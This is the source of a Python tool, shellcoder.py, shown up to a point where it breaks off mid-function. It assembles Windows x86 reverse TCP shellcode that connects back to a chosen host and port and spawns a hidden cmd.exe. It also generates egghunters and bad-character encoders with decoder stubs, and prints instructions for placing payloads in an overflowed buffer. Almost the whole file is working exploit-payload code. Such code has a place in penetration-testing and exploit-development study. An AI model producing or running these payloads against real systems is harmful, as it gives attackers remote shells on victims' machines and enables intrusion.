#!/usr/bin/env python3
"""
shellcoder.py - x86 Windows shellcode generator + encoder

Commands:
  encode  -  generate reverse shellcode, encode it, produce decoder stub
  decode  -  reverse-decode an encoded payload (verification)
  egghunter - generate x86 egghunter (dynamic | int2e | seh method)

Shellcode source:
  -l / -p        generate reverse TCP shell with LHOST:LPORT

Examples:
  python shellcoder.py encode -l 192.168.1.10 -p 4444 -b 00 0a 0d
  python shellcoder.py encode -l 192.168.1.10 -p 4444 -b 0x00-0x2f
  python shellcoder.py encode -l 192.168.1.10 -p 443  -b 00 0a 0d -m add -k 3b
  python shellcoder.py decode -i "\\xeb..." -b 00 0a 0d -m xor -k 0f
"""

import re
import sys
import argparse

try:
    import keystone as ks
except ImportError:
    print("[!] keystone-engine not found. Install: pip install keystone-engine")
    sys.exit(1)


# ============================================================
#  Dynamic API resolution helpers
# ============================================================

def _to_sin_ip(ip):
    parts = [format(int(b), "02x") for b in ip.split(".")]
    parts.reverse()
    return "0x" + "".join(parts)


def _to_sin_port(port):
    h = format(int(port), "04x")
    return "0x" + h[2:4] + h[0:2]


def _ror32(value, count):
    return ((value >> count) | (value << (32 - count))) & 0xFFFFFFFF


def _push_hash(fn_name):
    """Compute ROR-13 hash of a Windows API name and return a PUSH instruction."""
    edx = 0
    for i, ch in enumerate(fn_name):
        edx += ord(ch)
        if i < len(fn_name) - 1:
            edx = _ror32(edx, 0x0d)
    return f"push {hex(edx)};"


# ============================================================
#  Shared PEB traversal + find_function block
# ============================================================

_PEB_BLOCK = """
    mov ebp, esp;
    add esp, 0xfffff9f0;
find_kernel32:
    xor ecx, ecx;
    mov esi, fs:[ecx+30h];
    mov esi, [esi+0Ch];
    mov esi, [esi+1Ch];
next_module:
    mov ebx, [esi+8h];
    mov edi, [esi+20h];
    mov esi, [esi];
    cmp [edi+12*2], cx;
    jne next_module;
find_function_shorten:
    jmp find_function_shorten_bnc;
find_function_ret:
    pop esi;
    mov [ebp+0x04], esi;
    jmp resolve_symbols_kernel32;
find_function_shorten_bnc:
    call find_function_ret;
find_function:
    pushad;
    mov eax, [ebx+0x3c];
    mov edi, [ebx+eax+0x78];
    add edi, ebx;
    mov ecx, [edi+0x18];
    mov eax, [edi+0x20];
    add eax, ebx;
    mov [ebp-4], eax;
find_function_loop:
    jecxz find_function_finished;
    dec ecx;
    mov eax, [ebp-4];
    mov esi, [eax+ecx*4];
    add esi, ebx;
compute_hash:
    xor eax, eax;
    cdq;
    cld;
compute_hash_again:
    lodsb;
    test al, al;
    jz compute_hash_finished;
    ror edx, 0x0d;
    add edx, eax;
    jmp compute_hash_again;
compute_hash_finished:
find_function_compare:
    cmp edx, [esp+0x24];
    jnz find_function_loop;
    mov edx, [edi+0x24];
    add edx, ebx;
    mov cx, [edx+2*ecx];
    mov edx, [edi+0x1c];
    add edx, ebx;
    mov eax, [edx+4*ecx];
    add eax, ebx;
    mov [esp+0x1c], eax;
find_function_finished:
    popad;
    ret;
resolve_symbols_kernel32:
"""


# ============================================================
#  Shellcode generators
# ============================================================

def gen_rev_shell(lhost, lport):
    """
    Compact Windows x86 reverse TCP shell.
    APIs resolved dynamically via PEB traversal + ROR-13 hash.
    Always calls ExitThread(0) after spawning cmd.exe so the exploit
    thread exits cleanly without killing the target process.

    ebp slot map:
      [+0x04] find_function  [+0x10] LoadLibraryA   [+0x14] CreateProcessA
      [+0x18] ExitThread     [+0x1C] WSAStartup      [+0x20] WSASocketA
      [+0x24] WSAConnect
    """
    sin_ip   = _to_sin_ip(lhost)
    sin_port = _to_sin_port(lport)

    return "\n".join([
        "start:",
        _PEB_BLOCK,
        _push_hash("LoadLibraryA"),
        "    call dword ptr [ebp+0x04];",
        "    mov [ebp+0x10], eax;",
        _push_hash("CreateProcessA"),
        "    call dword ptr [ebp+0x04];",
        "    mov [ebp+0x14], eax;",
        _push_hash("ExitThread"),
        "    call dword ptr [ebp+0x04];",
        "    mov [ebp+0x18], eax;",
        "load_ws2_32:",
        "    xor eax, eax;",
        "    mov ax, 0x6c6c;",
        "    push eax;",
        "    push 0x642e3233;",
        "    push 0x5f327377;",              # "ws2_32.dll"
        "    push esp;",
        "    call dword ptr [ebp+0x10];",    # LoadLibraryA("ws2_32.dll")
        "resolve_symbols_ws2_32:",
        "    mov ebx, eax;",
        _push_hash("WSAStartup"),
        "    call dword ptr [ebp+0x04];",
        "    mov [ebp+0x1C], eax;",
        _push_hash("WSASocketA"),
        "    call dword ptr [ebp+0x04];",
        "    mov [ebp+0x20], eax;",
        _push_hash("WSAConnect"),
        "    call dword ptr [ebp+0x04];",
        "    mov [ebp+0x24], eax;",
        "call_wsastartup:",
        "    sub esp, 0x400;",
        "    push esp;",
        "    xor eax, eax;",
        "    mov ax, 0x0202;",
        "    push eax;",
        "    call dword ptr [ebp+0x1C];",    # WSAStartup(2.2, &buf)
        "call_wsasocketa:",
        "    xor eax, eax;",
        "    push eax;",
        "    push eax;",
        "    push eax;",
        "    mov al, 0x06;",
        "    push eax;",
        "    sub al, 0x05;",
        "    push eax;",
        "    inc eax;",
        "    push eax;",
        "    call dword ptr [ebp+0x20];",    # WSASocketA(AF_INET,SOCK_STREAM,IPPROTO_TCP,0,0,0)
        "call_wsaconnect:",
        "    mov esi, eax;",
        "    xor eax, eax;",
        "    push eax;",
        "    push eax;",
        f"   push {sin_ip};",
        f"   mov ax, {sin_port};",
        "    shl eax, 0x10;",
        "    add ax, 0x02;",                 # AF_INET
        "    push eax;",
        "    push esp;",
        "    pop edi;",
        "    xor eax, eax;",
        "    push eax;",
        "    push eax;",
        "    push eax;",
        "    push eax;",
        "    add al, 0x10;",
        "    push eax;",
        "    push edi;",
        "    push esi;",
        "    call dword ptr [ebp+0x24];",    # WSAConnect(s, &addr, 16, 0, 0, 0, 0)
        "create_startupinfoa:",
        "    push esi;",                     # hStdError  = socket
        "    push esi;",                     # hStdOutput = socket
        "    push esi;",                     # hStdInput  = socket
        "    xor eax, eax;",
        "    push eax;",
        "    push eax;",
        "    mov ah, 0x01;",                 # eax = 0x100
        "    inc eax;",                      # eax = 0x101 = STARTF_USESTDHANDLES|STARTF_USESHOWWINDOW
        "    push eax;",                     # dwFlags — wShowWindow=0=SW_HIDE already in next push
        "    xor eax, eax;",
        "    push eax;",
        "    push eax;",
        "    push eax;",
        "    push eax;",
        "    push eax;",
        "    push eax;",
        "    push eax;",
        "    push eax;",
        "    push eax;",
        "    push eax;",
        "    mov al, 0x44;",
        "    push eax;",                     # cb = sizeof(STARTUPINFO) = 0x44
        "    push esp;",
        "    pop edi;",                      # edi = &STARTUPINFOA
        "create_cmd_string:",
        "    mov eax, 0xff9a879b;",
        "    neg eax;",                      # eax = 0x00657865 = ".exe" without null
        "    push eax;",
        "    push 0x2e646d63;",              # "cmd."
        "    push esp;",
        "    pop ebx;",                      # ebx = "cmd.exe"
        "call_createprocessa:",
        "    mov eax, esp;",
        "    xor ecx, ecx;",
        "    mov cx, 0x390;",
        "    sub eax, ecx;",
        "    push eax;",                     # lpProcessInformation
        "    push edi;",                     # lpStartupInfo
        "    xor eax, eax;",
        "    push eax;",                     # lpCurrentDirectory = NULL
        "    push eax;",                     # lpEnvironment = NULL
        "    mov al, 0x08;",
        "    shl eax, 0x18;",               # CREATE_NO_WINDOW = 0x08000000
        "    push eax;",
        "    xor eax, eax;",
        "    inc eax;",
        "    push eax;",                     # bInheritHandles = TRUE
        "    dec eax;",
        "    push eax;",                     # lpThreadAttributes = NULL
        "    push eax;",                     # lpProcessAttributes = NULL
        "    push ebx;",                     # lpCommandLine = "cmd.exe"
        "    push eax;",                     # lpApplicationName = NULL
        "    call dword ptr [ebp+0x14];",    # CreateProcessA (headless)
        "exit_thread:",
        "    xor ecx, ecx;",
        "    push ecx;",
        "    call dword ptr [ebp+0x18];",    # ExitThread(0)
    ])


# ============================================================
#  Egghunter (Windows x86, NtDisplayString syscall method)
# ============================================================

def _egg_dword(tag):
    """Convert 4-char string to little-endian DWORD hex string for ASM."""
    b = tag.encode("latin-1")
    val = b[0] | (b[1] << 8) | (b[2] << 16) | (b[3] << 24)
    return hex(val)


def find_egg(bad_set, preferred="w00t"):
    """
    Find a 4-byte egg tag whose bytes (and their DWORD) avoid bad_set.
    Tries preferred first, then searches printable ASCII combinations.
    """
    def valid(tag):
        b = tag.encode("latin-1")
        if any(c in bad_set for c in b):
            return False
        val = b[0] | (b[1] << 8) | (b[2] << 16) | (b[3] << 24)
        return not any(((val >> (8*i)) & 0xFF) in bad_set for i in range(4))

    if valid(preferred):
        return preferred

    chars = [c for c in range(0x21, 0x7F) if c not in bad_set]
    for a in chars:
        for b in chars:
            for c_ in chars:
                for d in chars:
                    tag = chr(a) + chr(b) + chr(c_) + chr(d)
                    if valid(tag):
                        return tag
    return None


def _load_eax_imm(n, bad_set):
    """
    Null-byte-free ASM to set eax = n (n <= 0xFFFF).
    Avoids push imm32 which always zero-pads to 4 bytes.
    Uses xor+mov ax (16-bit immediate, no padding) or XOR trick if needed.
    """
    lo, hi = n & 0xFF, (n >> 8) & 0xFF
    if lo not in bad_set and (hi == 0 or hi not in bad_set):
        if n <= 0xFF:
            return f"xor eax, eax; mov al, {hex(lo)};"
        return f"xor eax, eax; mov ax, {hex(n)};"
    # XOR trick: find k where k and (k^n) have no bad bytes
    limit = 0xFF if n <= 0xFF else 0xFFFF
    for k in range(1, limit + 1):
        v = k ^ n
        kb = [k & 0xFF, (k >> 8) & 0xFF]
        vb = [v & 0xFF, (v >> 8) & 0xFF]
        if all(b not in bad_set for b in kb + vb):
            if n <= 0xFF:
                return f"xor eax, eax; mov al, {hex(k & 0xFF)}; xor al, {hex(v & 0xFF)};"
            return f"xor eax, eax; mov ax, {hex(k)}; xor ax, {hex(v)};"
    return f"xor eax, eax; mov ax, {hex(n)};"  # fallback


def gen_egghunter_asm(egg_dword_hex, syscall_num=0x02, bad_set=None):
    """
    NtAccessCheckAndAuditAlarm egghunter (~35 bytes).
    syscall_num defaults to 0x02 (XP). For other Windows versions get it with:
      WinDbg: u ntdll!NtAccessCheckAndAuditAlarm  -> read 'mov eax, N'
    Uses xor+mov ax instead of push imm32 to avoid null-byte zero-padding.
    """
    load_eax = _load_eax_imm(syscall_num, bad_set or set())
    return f"""
        xor edx, edx;
    next_page:
        or dx, 0x0fff;
    next_addr:
        inc edx;
        push edx;
        {load_eax}
        int 0x2e;
        cmp al, 0x05;
        pop edx;
        je next_page;
        mov eax, {egg_dword_hex};
        mov edi, edx;
        cld;
        scasd;
        jne next_addr;
        scasd;
        jne next_addr;
        jmp edi;
    """


def gen_egghunter_dynamic_asm(egg_dword_hex):
    """
    Dynamic NtAccessCheckAndAuditAlarm egghunter (~80 bytes).
    Resolves the syscall number at runtime:
      TEB -> PEB -> Ldr -> ntdll exports -> NtAccessCheckAndAuditAlarm -> [func+1]
    No hardcoded syscall number. Works on any x86 Windows version.
    All null-byte-free. ebx holds the resolved syscall during the hunt loop.
    """
    return f"""
        xor ebx, ebx;
        mov ebx, dword ptr fs:[ebx + 0x30];
        mov ebx, [ebx + 0x0c];
        mov esi, [ebx + 0x14];
        mov esi, [esi];
        mov edi, [esi + 0x10];
        mov eax, [edi + 0x3c];
        add eax, edi;
        mov eax, [eax + 0x78];
        add eax, edi;
        xor ecx, ecx;
    find_name:
        mov esi, [eax + 0x20];
        add esi, edi;
        mov esi, [esi + ecx * 4];
        add esi, edi;
        cmp dword ptr [esi],      0x6341744e;
        jnz next_name;
        cmp dword ptr [esi + 4],  0x73736563;
        jnz next_name;
        cmp dword ptr [esi + 8],  0x63656843;
        jnz next_name;
        cmp dword ptr [esi + 12], 0x646e416b;
        jnz next_name;
        jmp get_ordinal;
    next_name:
        inc ecx;
        jmp find_name;
    get_ordinal:
        mov esi, [eax + 0x24];
        add esi, edi;
        movzx ebx, word ptr [esi + ecx * 2];
        mov esi, [eax + 0x1c];
        add esi, edi;
        mov esi, [esi + ebx * 4];
        add esi, edi;
        mov ebx, [esi + 1];
        xor edx, edx;
    next_page:
        or dx, 0x0fff;
    next_addr:
        inc edx;
        push edx;
        push ebx;
        pop eax;
        int 0x2e;
        cmp al, 0x05;
        pop edx;
        je next_page;
        mov eax, {egg_dword_hex};
        mov edi, edx;
        cld;
        scasd;
        jne next_addr;
        scasd;
        jne next_addr;
        jmp edi;
    """


def gen_egghunter_seh_asm(egg_dword_hex):
    """
    SEH-based egghunter (84 bytes).  Works on ALL x86 Windows including WOW64.

    Uses a backward call/pop to get the handler address PIC — avoids the
    fnstenv/FPU trick which is unreliable in freshly-created remote threads.

    Layout (all offsets fixed, independent of egg value):
      0:  jmp  _install         (EB 4D — forward 77 bytes to offset 79)
      2:  _seh_handler          (23 bytes — EXCEPTION_DISPOSITION handler)
      25: _pop_ip               (pop + sub 82 — computes &_seh_handler)
      ..  SEH install + scan loop
      79: _install: call _pop_ip (E8 C5 FF FF FF — backward call to offset 25)

    After 'call _pop_ip', ecx = (call_ret_addr = offset84) - 82 = offset 2
    = &_seh_handler.  Stack is clean after 'pop ecx' undoes the CALL push.

    Handler: reads CONTEXT.Edx via [esp+0x0C]+0xA8, advances to next page
    with (edx | 0x0FFF) + 1, returns ExceptionContinueExecution (0).

    No null bytes, 0x0A, or 0x0D for bad-char set {{00,0a,0d}}.
    """
    return f"""
        jmp  _install;
    _seh_handler:
        mov  ecx, dword ptr [esp+0x0c];
        xor  eax, eax;
        mov  al, 0xa8;
        add  ecx, eax;
        mov  eax, dword ptr [ecx];
        or   al, 0xff;
        or   ah, 0x0f;
        inc  eax;
        mov  dword ptr [ecx], eax;
        xor  eax, eax;
        ret;
    _pop_ip:
        pop  ecx;
        sub  ecx, 0x52;
        push ecx;
        xor  ebx, ebx;
        push dword ptr fs:[ebx];
        mov  dword ptr fs:[ebx], esp;
        xor  edx, edx;
        or   dx, 0x0fff;
        inc  edx;
    _seh_next:
        mov  eax, dword ptr [edx];
        cmp  eax, {egg_dword_hex};
        jne  _seh_inc;
        mov  eax, dword ptr [edx+0x04];
        cmp  eax, {egg_dword_hex};
        jne  _seh_inc;
        xor  ebx, ebx;
        pop  dword ptr fs:[ebx];
        pop  ecx;
        lea  edi, dword ptr [edx+0x08];
        jmp  edi;
    _seh_inc:
        inc  edx;
        jmp  _seh_next;
    _install:
        call _pop_ip;
    """


def build_egghunter(egg_tag, bad_set, method="dynamic", verbose=False, syscall_num=0x02):
    """Assemble egghunter, validate against bad_set."""
    egg_hex = _egg_dword(egg_tag)
    if method == "seh":
        asm = gen_egghunter_seh_asm(egg_hex)
    elif method == "dynamic":
        asm = gen_egghunter_dynamic_asm(egg_hex)
    else:
        asm = gen_egghunter_asm(egg_hex, syscall_num, bad_set)

    if verbose:
        print(f"\n[*] Egghunter ASM (method={method}, egg={egg_tag!r} = {egg_hex}):\n{asm}")

    engine = ks.Ks(ks.KS_ARCH_X86, ks.KS_MODE_32)
    try:
        encoding, _ = engine.asm(asm)
    except ks.KsError as e:
        print(f"[!] Egghunter assembly failed: {e}")
        sys.exit(1)

    return bytearray(encoding), egg_tag, asm


def cmd_egghunter(args, bad_set):
    """Generate and validate a Windows x86 egghunter (int2e or seh method)."""
    preferred = getattr(args, "egg", "w00t") or "w00t"
    method    = getattr(args, "method", "int2e") or "int2e"

    egg = find_egg(bad_set, preferred)
    if egg is None:
        print("[!] Cannot find a valid egg tag with these bad chars.")
        sys.exit(1)
    if egg != preferred:
        print(f"[*] '{preferred}' contains bad chars - using '{egg}' instead.")

    syscall_num = getattr(args, "syscall_num", 0x02) or 0x02
    if method == "int2e":
        print(f"[*] Syscall num   : {hex(syscall_num)}")
        if syscall_num == 0x02:
            print(f"[!] 0x02 is XP only. Get the correct number for your target:")
            print(f"    WinDbg: u ntdll!NtAccessCheckAndAuditAlarm  -> read 'mov eax, N'")
            print(f"    Then rerun with: --syscall <N>")
    do_encode = getattr(args, "encode", False)
    # When the egghunter is wrapped in a decoder, only the delivered bytes
    # need to avoid bad chars. Let the decoded int2e hunter use the compact
    # syscall load sequence even if it contains bytes from bad_set.
    hunter_bad_set = set() if do_encode and method == "int2e" else bad_set
    eh_bytes, egg_tag, asm = build_egghunter(egg, hunter_bad_set, method, args.verbose, syscall_num)

    hits = bad_hits(eh_bytes, bad_set)

    if hits and not do_encode:
        report_hits("egghunter", hits)
        print("\n[!] Egghunter itself contains bad chars.")
        if method in ("int2e", "dynamic"):
            print("[*] Try --method seh  OR  add --encode to XOR-encode the egghunter stub")
        print(f"\n[*] Egghunter ASM:\n{asm}")
        sys.exit(1)

    egg_bytes = egg_tag.encode("latin-1")
    egg_hex   = _egg_dword(egg_tag)

    method_label = {
        "dynamic": "int 0x2e / NtAccessCheckAndAuditAlarm (dynamic syscall, any x86 Windows, ~80 bytes)",
        "int2e":   f"int 0x2e / NtAccessCheckAndAuditAlarm (syscall {hex(syscall_num)}, ~35 bytes)",
        "seh":     "SEH-based (any x86 Windows + WOW64, ~67 bytes)",
    }
    print(f"\n[+] Egg tag       : {egg_tag!r}  ({egg_hex})")
    print(f"[+] Egg bytes     : {egg_bytes.hex()}  (x2 = {(egg_bytes*2).hex()})")
    print(f"[+] Method        : {method_label.get(method, method)}")

    if not do_encode:
        print(f"[+] Egghunter     : {len(eh_bytes)} bytes (clean)")
        emit("Egghunter shellcode", eh_bytes, args.format)
        if args.store:
            with open(args.store, "wb") as f:
                f.write(eh_bytes)
            print(f"\n[+] Saved to: {args.store}")
        egg_py = fmt_python(egg_bytes * 2)
        print(f"""
[*] HOW TO USE:
    1. Overflow buffer (small space):
       shellcode = {fmt_python(eh_bytes)}

    2. Somewhere accessible in memory (env var, other input, etc.):
       egg_prefix = {egg_py}
       full_payload = egg_prefix + your_shellcode_bytes

    3. Generate your shellcode:
       python shellcoder.py encode -l <IP> -p <PORT> -b <BAD_CHARS>

    4. The egghunter will scan all memory, find egg+egg, and jump to your shellcode.
""")
        return

    if method == "int2e" and set(range(0x30)).issubset(bad_set):
        observed_mangled = {0xc1, 0xfd, 0xae, 0x7c}
        missing = observed_mangled - bad_set
        if missing:
            bad_set = set(bad_set) | observed_mangled
            print("[*] Target mangled encoded bytes c1 fd ae 7c in WinDbg - avoiding them too.")

    # ---- XOR-encode the egghunter to eliminate bad bytes ----
    enc_method = getattr(args, "encode_method", "xor") or "xor"
    forced_key = getattr(args, "encode_key", None)

    if hits:
        print(f"[*] Egghunter has {len(hits)} bad byte(s) — encoding with {enc_method.upper()}...")
    else:
        print(f"[*] --encode set — wrapping egghunter in {enc_method.upper()} decoder stub...")

    rotating_keys = None
    table_keys = None
    key, encoded = find_key(eh_bytes, bad_set, enc_method, forced_key)

    if key is None:
        if forced_key is not None:
            print(f"[!] Key 0x{forced_key:02x} produces bad chars in the encoded egghunter.")
            sys.exit(1)
        print(f"[*] Single-byte {enc_method.upper()} failed — trying rotating XOR (4-byte key)...")
        rotating_keys = find_rotating_key(eh_bytes, bad_set, key_size=4)
        if rotating_keys is None:
            print("[*] Rotating XOR failed - trying table XOR fallback...")
            table_keys, encoded = find_table_xor(eh_bytes, bad_set)
            if table_keys is None:
                print("[!] Table XOR also failed. Bad char set too restrictive.")
                sys.exit(1)
        else:
            encoded = rotating_xor_apply(eh_bytes, rotating_keys)

    if table_keys is not None:
        print(f"[+] Encode method : TABLE XOR  key table={len(table_keys)} bytes")
        stub_bytes, stub_asm = build_table_xor_stub(
            len(encoded), bad_set, args.verbose)
    elif rotating_keys:
        print(f"[+] Encode method : ROTATING XOR  key=[{', '.join(hex(k) for k in rotating_keys)}]")
        if getattr(args, "tiny", False):
            try:
                stub_bytes, stub_asm = build_fnstenv_rotating_stub(
                    rotating_keys, len(encoded), bad_set, args.verbose)
                print("[+] Decoder mode  : TINY FNSTENV")
            except ValueError as e:
                print(f"[*] Tiny decoder unavailable: {e}. Falling back to call/pop decoder.")
                stub_bytes, stub_asm = build_rotating_stub(
                    rotating_keys, len(encoded), bad_set, args.verbose)
        else:
            stub_bytes, stub_asm = build_rotating_stub(
                rotating_keys, len(encoded), bad_set, args.verbose)
    else:
        print(f"[+] Encode method : {enc_method.upper()}  key=0x{key:02x}")
        stub_bytes, stub_asm = build_stub(
            enc_method, key, len(encoded), bad_set, args.verbose)

    stub_bad = bad_hits(stub_bytes, bad_set)
    if stub_bad and table_keys is None and forced_key is None:
        print("[*] Decoder stub contains bad chars - trying table XOR fallback...")
        table_keys, encoded = find_table_xor(eh_bytes, bad_set)
        if table_keys is None:
            print("[!] Table XOR also failed. Bad char set too restrictive.")
            sys.exit(1)
        print(f"[+] Encode method : TABLE XOR  key table={len(table_keys)} bytes")
        stub_bytes, stub_asm = build_table_xor_stub(
            len(encoded), bad_set, args.verbose)
        stub_bad = bad_hits(stub_bytes, bad_set)

    if report_hits("decoder stub", stub_bad):
        print(f"\n[*] Stub ASM:\n{stub_asm}")
        print("[!] Try a different --encode-key or --encode-method.")
        sys.exit(1)

    final = stub_bytes + encoded
    if table_keys is not None:
        final += table_keys
    final_bad = bad_hits(final, bad_set)
    if final_bad:
        report_hits("encoded egghunter (final)", final_bad)
        sys.exit(1)

    print(f"[+] Raw egghunter : {len(eh_bytes)} bytes")
    print(f"[+] Decoder stub  : {len(stub_bytes)} bytes (clean)")
    print(f"[+] Encoded hunter: {len(encoded)} bytes")
    if table_keys is not None:
        print(f"[+] Key table     : {len(table_keys)} bytes")
    print(f"[+] Final payload : {len(final)} bytes  *** ALL CLEAN [OK] ***")

    emit("Encoded egghunter (stub + encoded payload)", final, args.format)
    emit("Decoder stub only", stub_bytes, args.format)
    emit("Encoded egghunter only", encoded, args.format)
    if table_keys is not None:
        emit("Table XOR key bytes only", table_keys, args.format)

    if args.store:
        with open(args.store, "wb") as f:
            f.write(final)
        print(f"\n[+] Saved to: {args.store}")

    egg_py = fmt_python(egg_bytes * 2)
    print(f"""
[*] HOW TO USE (XOR-encoded egghunter):
    1. Overflow buffer — place the FULL encoded payload (stub + encoded hunter):
       shellcode = {fmt_python(final)}

    2. Somewhere accessible in memory (env var, other input, etc.):
       egg_prefix = {egg_py}
       full_payload = egg_prefix + your_shellcode_bytes

    3. Generate your (encoded) shellcode:
       python shellcoder.py encode -l <IP> -p <PORT> -b <BAD_CHARS>

    4. At runtime: stub decodes the egghunter in-place, egghunter scans
       memory, finds egg+egg, and jumps to your shellcode.
""")


def assemble_x86(asm_str):
    """Assemble x86 32-bit shellcode with Keystone. Returns bytearray."""
    engine = ks.Ks(ks.KS_ARCH_X86, ks.KS_MODE_32)
    try:
        encoding, _ = engine.asm(asm_str)
        return bytearray(encoding)
    except ks.KsError as e:
        print(f"[!] Shellcode assembly failed: {e}")
        sys.exit(1)


def get_raw_shellcode(args):
    """
    Return generated reverse TCP shellcode bytes.
    """
    asm = gen_rev_shell(args.lhost, args.lport)
    print(f"[*] Generating : reverse TCP shell -> {args.lhost}:{args.lport}")
    raw = assemble_x86(asm)
    print(f"[*] Raw size   : {len(raw)} bytes")
    return raw


# ============================================================
#  Bad chars / IO utilities
# ============================================================

def _parse_bad_char_byte(token):
    t = token.strip().lower().replace("\\x", "").replace("0x", "")
    if not t:
        raise ValueError("empty bad char token")
    value = int(t, 16)
    if not 0 <= value <= 0xFF:
        raise ValueError(f"bad char out of byte range: {token}")
    return value


def _add_bad_char_range(result, start_token, end_token):
    start = _parse_bad_char_byte(start_token)
    end = _parse_bad_char_byte(end_token)
    if start > end:
        raise ValueError(f"bad char range starts after it ends: {start_token}-{end_token}")
    result.update(range(start, end + 1))


def parse_bad_chars(tokens):
    result = set()
    i = 0
    while i < len(tokens):
        t = tokens[i].strip().lower()
        if not t:
            i += 1
            continue

        if i + 2 < len(tokens) and tokens[i + 1].strip() == "-":
            _add_bad_char_range(result, t, tokens[i + 2])
            i += 3
            continue

        if "-" in t:
            parts = t.split("-")
            if len(parts) != 2:
                raise ValueError(f"invalid bad char range: {tokens[i]}")
            _add_bad_char_range(result, parts[0], parts[1])
        else:
            result.add(_parse_bad_char_byte(t))
        i += 1
    return result


def bad_hits(data, bad_set):
    return [(i, b) for i, b in enumerate(data) if b in bad_set]


def report_hits(label, hits):
    if not hits:
        return False
    print(f"[!] Bad chars in {label}:")
    for i, b in hits:
        print(f"      [0x{i:04x}] = 0x{b:02x}")
    return True


# ============================================================
#  Output formats
# ============================================================

def fmt_python(data):
    return 'b"' + "".join(f"\\x{b:02x}" for b in data) + '"'


def fmt_c(data):
    rows, row = [], []
    for b in data:
        row.append(f"0x{b:02x}")
        if len(row) == 16:
            rows.append("    " + ", ".join(row) + ",")
            row = []
    if row:
        rows.append("    " + ", ".join(row))
    return "unsigned char sc[] = {\n" + "\n".join(rows) + "\n};"


def fmt_hex(data):
    return data.hex()


def emit(label, data, fmt):
    fns = {"python": fmt_python, "c": fmt_c, "hex": fmt_hex}
    sep = "-" * 60
    print(f"\n{sep}")
    print(f"  {label}  ({len(data)} bytes)")
    print(sep)
    if fmt == "raw":
        sys.stdout.buffer.write(data)
    else:
        print(fns.get(fmt, fmt_python)(data))


# ============================================================
#  Encoding schemes
# ============================================================

def xor_apply(data, key):  return bytearray(b ^ key for b in data)
def add_apply(data, key):  return bytearray((b + key) & 0xFF for b in data)
def sub_apply(data, key):  return bytearray((b - key) & 0xFF for b in data)

SCHEME = {
    "xor": (xor_apply, xor_apply),
    "add": (add_apply, sub_apply),
    "sub": (sub_apply, add_apply),
}


def find_key(raw, bad_set, method, forced=None):
    """Find encoding key that produces zero bad chars in the output."""
    encode_fn = SCHEME[method][0]
    candidates = [forced] if forced is not None else range(1, 256)
    for key in candidates:
        if key in bad_set:
            continue
        encoded = encode_fn(raw, key)
        if not bad_hits(encoded, bad_set):
            return key, encoded
    return None, None


# ============================================================
#  Rotating XOR (4-byte key) -- fallback when single-byte fails
# ============================================================

def _safe_mem_disp(bad_set):
    """
    Find the smallest positive disp8 not in bad_set.
    Used to replace [esi] (ModRM 0x06, often bad) with [esi+disp].
    Returns None only if every byte 1-255 is banned (impossible in practice).
    """
    for d in range(1, 256):
        if d not in bad_set:
            return d
    return None

def rotating_xor_apply(data, keys):
    """XOR each byte with keys[i % len(keys)]. Self-inverse."""
    return bytearray(b ^ keys[i % len(keys)] for i, b in enumerate(data))


def find_rotating_key(raw, bad_set, key_size=4):
    """
    Find key_size independent key bytes for rotating XOR.
    Each key byte is solved independently for its own subset of positions.
    """
    keys = []
    for group in range(key_size):
        group_bytes = raw[group::key_size]
        for k in range(1, 256):
            if k in bad_set:
                continue
            if all((b ^ k) not in bad_set for b in group_bytes):
                keys.append(k)
                break
        else:
            return None
    return keys


def find_best_rotating_key(raw, bad_set, min_key_size=4, max_key_size=128):
    """Find the smallest clean rotating XOR key table that encodes raw."""
    for key_size in range(min_key_size, max_key_size + 1):
        if key_size in bad_set:
            continue
        keys = find_rotating_key(raw, bad_set, key_size)
        if keys is not None:
            return keys, rotating_xor_apply(raw, keys)
    return None, None


def find_table_xor(raw, bad_set):
    """
    Last-resort encoder for dense bad-char sets.
    Stores one clean XOR key byte per payload byte after the encoded payload.
    This is larger than a rotating key, but it can handle ranges like 00-2f.
    """
    allowed = [b for b in range(1, 256) if b not in bad_set]
    keys = bytearray()
    encoded = bytearray()
    for b in raw:
        for k in allowed:
            e = b ^ k
            if e not in bad_set:
                keys.append(k)
                encoded.append(e)
                break
        else:
            return None, None
    return keys, encoded


def _min_safe_rel8(bad_set):
    for b in range(1, 0x80):
        if b not in bad_set:
            return b
    return None


def _set_reg8_asm(reg, n, bad_set):
    if not 0 <= n <= 0xFF:
        raise ValueError("8-bit register load value out of range")
    if n not in bad_set:
        return f"xor edx, edx; mov {reg}, {hex(n)};"
    for a in range(1, 256):
        b = a ^ n
        if a not in bad_set and b not in bad_set:
            return f"xor edx, edx; mov {reg}, {hex(a)}; xor {reg}, {hex(b)};"
    raise ValueError(f"Cannot load {reg} with a bad-char-safe immediate sequence")


def _add_edi_asm(n, bad_set):
    """
    Advance EDI by n without embedding bad bytes.
    Prefers add edi, imm8 chunks; falls back to inc edi for tiny counts.
    """
    if n <= 0:
        return ""
    # add/sub r32, imm8 sign-extends the immediate. For small increments whose
    # positive byte is bad (for example 0x2a under 00-2f), subtracting the
    # two's-complement negative form is much smaller than repeated INCs.
    if n <= 0x7f:
        if not bad_hits(bytearray([0x83, 0xc7, n]), bad_set):
            return f"add edi, {hex(n)};"
        neg = (-n) & 0xff
        if not bad_hits(bytearray([0x83, 0xef, neg]), bad_set):
            return f"sub edi, -{hex(n)};"
    safe = [i for i in range(0x30, 0x80) if i not in bad_set]
    if not safe:
        return " ".join("inc edi;" for _ in range(n))

    if n < min(safe):
        return " ".join("inc edi;" for _ in range(n))

    chunks = []
    remaining = n
    while remaining >= min(safe):
        chunk = min(max(safe), remaining)
        chunks.append(chunk)
        remaining -= chunk

    if remaining:
        need = min(safe) - remaining
        for i in range(len(chunks) - 1, -1, -1):
            if chunks[i] - need in safe:
                chunks[i] -= need
                chunks.append(min(safe))
                remaining = 0
                break
        if remaining:
            chunks.extend([1] * remaining)

    parts = []
    for chunk in chunks:
        if chunk in safe:
            parts.append(f"add edi, {hex(chunk)};")
        else:
            parts.extend(["inc edi;"] * chunk)
    return " ".join(parts)


def build_table_xor_stub(payload_len, bad_set, verbose=False):
    """Decoder stub for table XOR: [stub][encoded payload][key bytes]."""
    disp = _safe_mem_disp(bad_set)
    if disp is None:
        raise ValueError("Cannot find safe disp byte -- bad_set covers all 255 values")

    dh = hex(disp)
    ctr = _counter_asm(payload_len, bad_set)
    advance = _add_edi_asm(payload_len, bad_set)
    engine = ks.Ks(ks.KS_ARCH_X86, ks.KS_MODE_32)
    last_error = None
    for pad_count in range(0, 128):
        padding = " ".join("inc eax;" for _ in range(pad_count))
        asm = (
            "    jmp call_stub;\n"
            "decoder:\n"
            "    pop esi;\n"
